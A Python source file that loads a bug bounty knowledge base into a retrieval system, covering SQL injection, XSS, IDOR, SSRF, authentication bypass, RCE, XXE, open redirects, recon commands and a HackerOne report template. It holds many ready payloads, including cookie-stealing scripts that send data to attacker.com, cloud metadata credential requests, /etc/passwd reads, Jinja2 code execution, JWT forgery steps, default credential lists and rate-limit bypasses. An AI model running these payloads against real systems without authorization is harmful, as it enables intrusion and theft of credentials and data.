from rag import add_knowledge

def load_knowledge():

    # ─────────────────────────────────────────
    # SQL INJECTION
    # ─────────────────────────────────────────
    add_knowledge("sqli_core", """
VULNERABILITY: SQL Injection (OWASP A03:2021 | CWE-89)
CVE EXAMPLES: CVE-2023-23752 (Joomla), CVE-2022-22963 (Spring), CVE-2021-44228 adjacent patterns
REAL H1 REPORT PATTERN: Researcher found SQLi in search parameter returning full DB dump
DETECTION PAYLOADS:
  ' OR '1'='1
  ' OR 1=1--
  '; SELECT sleep(5)--
  ' UNION SELECT null,null,null--
  ' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
BLIND SQLi:
  ' AND SLEEP(5)--
  ' AND 1=1--  (true)
  ' AND 1=2--  (false, different response = vulnerable)
TOOLS: sqlmap -u "https://target.com/search?q=test" --dbs --batch
IMPACT: Full database read, authentication bypass, data exfiltration
BOUNTY RANGE: $500 - $30,000
PROGRAMS THAT PAY WELL: HackerOne, Shopify, GitLab
""", {"category": "sqli", "severity": "critical"})

    # ─────────────────────────────────────────
    # XSS
    # ─────────────────────────────────────────
    add_knowledge("xss_core", """
VULNERABILITY: Cross-Site Scripting XSS (OWASP A03:2021 | CWE-79)
CVE EXAMPLES: CVE-2023-3519 (Citrix), CVE-2022-0330 (WordPress plugin XSS)
REAL H1 REPORT PATTERN: Stored XSS in profile bio field executing on admin panel view
REFLECTED XSS PAYLOADS:
  <script>alert(document.cookie)</script>
  <img src=x onerror=alert(1)>
  "><svg onload=alert(1)>
  javascript:alert(1)
  <iframe src="javascript:alert(1)">
STORED XSS PAYLOADS:
  <script>fetch('https://attacker.com/?c='+document.cookie)</script>
  <img src=x onerror="this.src='https://attacker.com/?c='+document.cookie">
DOM XSS:
  #<img src=x onerror=alert(1)>
  Search for document.write, innerHTML, eval usage
BYPASS TECHNIQUES:
  <ScRiPt>alert(1)</ScRiPt>  (case bypass)
  <scr<script>ipt>alert(1)</scr</script>ipt>  (filter bypass)
  %3Cscript%3Ealert(1)%3C/script%3E  (URL encoding)
TOOLS: XSStrike, Dalfox, Burp Suite Scanner
IMPACT: Session hijacking, account takeover, credential theft
BOUNTY RANGE: $100 - $10,000
""", {"category": "xss", "severity": "high"})

    # ─────────────────────────────────────────
    # IDOR
    # ─────────────────────────────────────────
    add_knowledge("idor_core", """
VULNERABILITY: Insecure Direct Object Reference IDOR (OWASP A01:2021 | CWE-639)
CVE EXAMPLES: CVE-2023-20198 (Cisco IOS XE), multiple H1 reports on API endpoints
REAL H1 REPORT PATTERN: Changing order_id=1234 to order_id=1235 exposed another user's full order details and PII
DETECTION METHOD:
  1. Create two accounts (attacker + victim)
  2. Perform action as victim, capture request in Burp
  3. Replay request with attacker session but victim's ID
  4. If data returned = IDOR confirmed
ENDPOINTS TO TEST:
  /api/user/{id}
  /api/orders/{id}
  /api/invoices/{id}
  /profile?user_id=
  /download?file_id=
  /api/messages/{id}
PARAMETER TYPES TO TEST:
  Numeric IDs: 1234 -> 1235
  UUIDs: swap with another user's UUID
  Hashed IDs: decode and manipulate
  Encoded IDs: base64 decode, modify, re-encode
IMPACT: Unauthorized data access, PII exposure, account takeover
BOUNTY RANGE: $300 - $15,000
HIGH VALUE PROGRAMS: Shopify, Twitter/X, GitLab, HackerOne
""", {"category": "idor", "severity": "high"})

    # ─────────────────────────────────────────
    # SSRF
    # ─────────────────────────────────────────
    add_knowledge("ssrf_core", """
VULNERABILITY: Server-Side Request Forgery SSRF (OWASP A10:2021 | CWE-918)
CVE EXAMPLES: CVE-2021-26855 (Exchange ProxyLogon), CVE-2019-11510 (Pulse VPN)
REAL H1 REPORT PATTERN: URL parameter in webhook feature allowed internal AWS metadata access
BASIC PAYLOADS:
  http://localhost
  http://127.0.0.1
  http://0.0.0.0
  http://[::1]
  http://169.254.169.254/latest/meta-data/  (AWS metadata)
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
  http://metadata.google.internal/computeMetadata/v1/  (GCP)
  http://169.254.169.254/metadata/instance  (Azure)
BYPASS TECHNIQUES:
  http://127.1  (short IP)
  http://0177.0.0.1  (octal)
  http://2130706433  (decimal IP)
  http://localhost.attacker.com  (DNS rebinding)
  http://127.0.0.1:22  (internal port scan)
WHERE TO TEST:
  URL parameters: ?url=, ?webhook=, ?redirect=, ?image=, ?fetch=
  Import features, profile image URLs, PDF generators
TOOLS: Burp Collaborator, interactsh
IMPACT: Cloud metadata theft, internal network access, RCE
BOUNTY RANGE: $1,000 - $20,000
""", {"category": "ssrf", "severity": "critical"})

    # ─────────────────────────────────────────
    # AUTHENTICATION BYPASS
    # ─────────────────────────────────────────
    add_knowledge("auth_bypass", """
VULNERABILITY: Authentication Bypass (OWASP A07:2021 | CWE-287)
CVE EXAMPLES: CVE-2022-40684 (Fortinet auth bypass), CVE-2023-46747 (BIG-IP)
REAL H1 REPORT PATTERN: JWT algorithm confusion - changing alg:RS256 to alg:none bypassed verification
JWT ATTACKS:
  1. Algorithm confusion: change RS256 to HS256, sign with public key
  2. None algorithm: set alg to none, remove signature
  3. Weak secret: crack with hashcat -a 0 -m 16500 token.txt wordlist.txt
  4. Key injection: add new JWK to header
DEFAULT CREDENTIALS TO TEST:
  admin:admin, admin:password, admin:123456
  root:root, test:test, guest:guest
  administrator:administrator
OAUTH VULNERABILITIES:
  state parameter missing = CSRF
  redirect_uri not validated = token theft
  open redirect in redirect_uri
SESSION ATTACKS:
  Session fixation
  Session not invalidated after logout
  Predictable session tokens
TOOLS: jwt_tool, Burp Suite, Hydra
BOUNTY RANGE: $500 - $20,000
""", {"category": "auth", "severity": "critical"})

    # ─────────────────────────────────────────
    # RCE
    # ─────────────────────────────────────────
    add_knowledge("rce_core", """
VULNERABILITY: Remote Code Execution RCE (CWE-78, CWE-94)
CVE EXAMPLES: CVE-2021-44228 (Log4Shell), CVE-2022-22963 (Spring4Shell)
REAL H1 REPORT PATTERN: File upload accepting .phtml bypassing extension check, executing PHP code
COMMAND INJECTION PAYLOADS:
  ; whoami
  && id
  | cat /etc/passwd
  `id`
  $(id)
  ;sleep 5;  (blind detection)
FILE UPLOAD BYPASS:
  Change Content-Type to image/jpeg while uploading .php
  Double extensions: shell.php.jpg
  Null byte: shell.php%00.jpg
  PHP alternatives: .phtml, .php5, .pht, .shtml
TEMPLATE INJECTION (SSTI):
  {{7*7}} -> 49 = vulnerable
  ${7*7}
  <%= 7*7 %>
  {{config.items()}}  (Jinja2 info disclosure)
  {{''.__class__.__mro__[1].__subclasses__()}}  (Jinja2 RCE)
DESERIALIZATION:
  Java: ysoserial payloads
  PHP: unserialize() with crafted objects
  Python: pickle deserialization
TOOLS: commix, ysoserial, Burp Suite
IMPACT: Full server compromise, data breach
BOUNTY RANGE: $5,000 - $100,000+
""", {"category": "rce", "severity": "critical"})

    # ─────────────────────────────────────────
    # XXE
    # ─────────────────────────────────────────
    add_knowledge("xxe_core", """
VULNERABILITY: XML External Entity XXE (OWASP A05:2021 | CWE-611)
CVE EXAMPLES: CVE-2021-40438 (Apache mod_proxy), CVE-2019-0708 adjacent
REAL H1 REPORT PATTERN: XML import feature in SaaS app exposed /etc/passwd via XXE
BASIC PAYLOAD:
  <?xml version="1.0"?>
  <!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <root>&xxe;</root>
SSRF VIA XXE:
  <!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
BLIND XXE (out-of-band):
  <!DOCTYPE root [<!ENTITY xxe SYSTEM "http://your-burp-collaborator.net/">]>
WHERE TO TEST:
  File upload accepting XML, XLSX, DOCX, SVG
  API endpoints accepting Content-Type: application/xml
  SAML authentication requests
TOOLS: Burp Suite, xxeinjector
IMPACT: File read, SSRF, RCE in some cases
BOUNTY RANGE: $1,000 - $15,000
""", {"category": "xxe", "severity": "high"})

    # ─────────────────────────────────────────
    # OPEN REDIRECT
    # ─────────────────────────────────────────
    add_knowledge("open_redirect", """
VULNERABILITY: Open Redirect (CWE-601)
REAL H1 REPORT PATTERN: OAuth flow redirect_uri accepting external domains, used to steal tokens
PAYLOADS:
  ?redirect=https://evil.com
  ?url=//evil.com
  ?next=https://evil.com
  ?return_to=https://evil.com
  ?goto=https://evil.com
BYPASS TECHNIQUES:
  https://trusted.com@evil.com
  https://evil.com#trusted.com
  https://trusted.com.evil.com
  //evil.com
  \/\/evil.com
WHERE TO TEST:
  Login/logout redirect parameters
  OAuth redirect_uri
  Password reset links
  Email confirmation redirects
IMPACT: Phishing, OAuth token theft, credential harvesting
BOUNTY RANGE: $100 - $3,000
""", {"category": "redirect", "severity": "medium"})

    # ─────────────────────────────────────────
    # BUSINESS LOGIC
    # ─────────────────────────────────────────
    add_knowledge("business_logic", """
VULNERABILITY: Business Logic Flaws (CWE-840)
REAL H1 REPORT PATTERN: Negative quantity in cart resulted in money credit instead of charge
COMMON PATTERNS:
  1. Price manipulation: change price parameter in request
  2. Negative quantities: -1 items = credit
  3. Coupon abuse: apply same coupon multiple times
  4. Race conditions: double-spend, double-vote
  5. Workflow bypass: skip payment step by manipulating flow
  6. Privilege escalation: change role parameter user->admin
  7. Mass assignment: send extra parameters like is_admin=true
RACE CONDITION TESTING:
  Send same request simultaneously using Burp Turbo Intruder
  Example: redeem gift card 50 times in parallel
API PARAMETER TESTING:
  Add: is_admin=true, role=admin, premium=true
  Change: account_id to another user's ID
  Remove: required security parameters
IMPACT: Financial loss, unauthorized access, privilege escalation
BOUNTY RANGE: $500 - $50,000
HIGH VALUE: Shopify, PayPal, HackerOne programs with financial features
""", {"category": "logic", "severity": "high"})

    # ─────────────────────────────────────────
    # RECON METHODOLOGY
    # ─────────────────────────────────────────
    add_knowledge("recon_methodology", """
RECON METHODOLOGY FOR BUG BOUNTY (PROFESSIONAL):
PHASE 1 - PASSIVE RECON:
  subfinder -d target.com -silent -o subdomains.txt
  assetfinder --subs-only target.com >> subdomains.txt
  cat subdomains.txt | httpx -silent -o live.txt
PHASE 2 - ACTIVE RECON:
  nmap -sV -T3 --top-ports 1000 target.com
  whatweb target.com
  nuclei -l live.txt -t exposures/ -t vulnerabilities/
PHASE 3 - ENDPOINT DISCOVERY:
  ffuf -u https://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302
  katana -u https://target.com -o endpoints.txt
  waybackurls target.com | sort -u | tee wayback.txt
PHASE 4 - PARAMETER DISCOVERY:
  arjun -u https://target.com/api/endpoint
  gau target.com | grep "?" | tee params.txt
PHASE 5 - VULNERABILITY TESTING:
  nuclei -l live.txt -t cves/
  dalfox file live.txt (XSS)
  sqlmap -m urls.txt --batch (SQLi)
PHASE 6 - MANUAL TESTING:
  Burp Suite - intercept all requests
  Test IDOR on all ID parameters
  Check JWT tokens
  Test file uploads
BEST BEGINNER PROGRAMS: GitLab, Shopify, GitHub, Intigriti, HackerOne CTF
""", {"category": "methodology", "severity": "info"})

    # ─────────────────────────────────────────
    # NMAP ANALYSIS
    # ─────────────────────────────────────────
    add_knowledge("nmap_analysis", """
NMAP OUTPUT ANALYSIS GUIDE:
PORT 21 (FTP): Test anonymous login: ftp target.com (user: anonymous)
PORT 22 (SSH): Check version for CVEs, test weak creds with Hydra
PORT 80/443 (HTTP/HTTPS): Run nikto, ffuf, whatweb, check SSL cert
PORT 3306 (MySQL): Should NOT be public - test default creds root:root
PORT 5432 (PostgreSQL): Should NOT be public - test default creds
PORT 6379 (Redis): Check if auth disabled: redis-cli -h target ping
PORT 8080/8443: Admin panels - check for default creds, exposed configs
PORT 27017 (MongoDB): Check if auth disabled: mongo --host target
PORT 9200 (Elasticsearch): Check if open: curl http://target:9200/_cat/indices
PORT 2375 (Docker API): CRITICAL - unauthenticated Docker = RCE
CVE CORRELATION:
  OpenSSH < 8.5 = check CVE-2021-41617
  Apache < 2.4.51 = CVE-2021-41773 (path traversal/RCE)
  nginx < 1.20.1 = check known CVEs
""", {"category": "nmap", "severity": "info"})

    # ─────────────────────────────────────────
    # REPORT TEMPLATE
    # ─────────────────────────────────────────
    add_knowledge("report_template", """
BUG BOUNTY REPORT TEMPLATE (HACKERONE FORMAT):
TITLE: [Vulnerability Type] in [Component] allows [Impact]
SEVERITY: Critical/High/Medium/Low
CVSS SCORE: Calculate at cvssscalculator.com

SUMMARY:
A [vulnerability type] vulnerability exists in [component/endpoint] that allows [impact].
An attacker could [what they can do].

STEPS TO REPRODUCE:
1. Log in as a normal user
2. Navigate to [URL]
3. Intercept request with Burp Suite
4. Modify [parameter] to [value]
5. Forward request
6. Observe [malicious result]

PROOF OF CONCEPT:
[Attach screenshot or video]
[Include request/response]

IMPACT:
An attacker exploiting this vulnerability can [specific impact].
This affects [scope of affected users/data].

CVSS VECTOR: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N

REMEDIATION:
[Specific fix recommendation]

REFERENCES:
CWE: [CWE-ID]
OWASP: [relevant category]
""", {"category": "template", "severity": "info"})

    # ─────────────────────────────────────────
    # RATE LIMITING
    # ─────────────────────────────────────────
    add_knowledge("rate_limiting", """
VULNERABILITY: Missing Rate Limiting (CWE-307)
REAL H1 REPORT PATTERN: OTP endpoint had no rate limit, allowing brute force of 6-digit code in minutes
ENDPOINTS TO TEST:
  /login, /signin
  /forgot-password, /reset-password
  /api/otp, /verify, /confirm
  /register, /signup
  /api/send-email
TESTING METHOD:
  Burp Intruder: send 200 requests, check if blocked
  ffuf -u https://target.com/login -X POST -d "user=admin&pass=FUZZ" -w wordlist.txt
BYPASS TECHNIQUES IF RATE LIMIT EXISTS:
  Rotate IP via X-Forwarded-For header
  X-Forwarded-For: 1.2.3.FUZZ
  Change User-Agent per request
IMPACT: Account takeover via brute force, OTP bypass, enumeration
BOUNTY RANGE: $100 - $3,000
""", {"category": "rate_limiting", "severity": "medium"})

    # ─────────────────────────────────────────
    # BEGINNER PROGRAMS
    # ─────────────────────────────────────────
    add_knowledge("beginner_programs", """
BEST BUG BOUNTY PROGRAMS FOR BEGINNERS 2024:
1. GitLab - $100-$12,000. Well documented, fast response, good for IDOR/auth bugs
2. Shopify - $500-$50,000. Large attack surface, good for business logic and IDOR
3. GitHub Security - $617-$30,000. Clear scope, responsive team
4. Microsoft MSRC - $500-$100,000. Large scope, high payouts for critical
5. Google VRP - $100-$31,337. Competitive but highest prestige
6. Intigriti - European platform, less competition than HackerOne
7. YesWeHack - Growing platform, good for beginners
8. Open Bug Bounty - Free to join, XSS focused, good practice
9. HackerOne CTF - Legal practice environment, no real targets
10. Bugcrowd University programs - Structured learning path
STRATEGY FOR BEGINNERS:
  Week 1-2: GitLab (new features = fresh bugs)
  Week 3-4: Shopify API endpoints (IDOR goldmine)
  Month 2: GitHub (auth and permission bugs)
  Follow Twitter/X: @NahamSec, @jhaddix, @TomNomNom for tips
""", {"category": "programs", "severity": "info"})

    print("Knowledge base loaded successfully.")

if __name__ == "__main__":
    load_knowledge()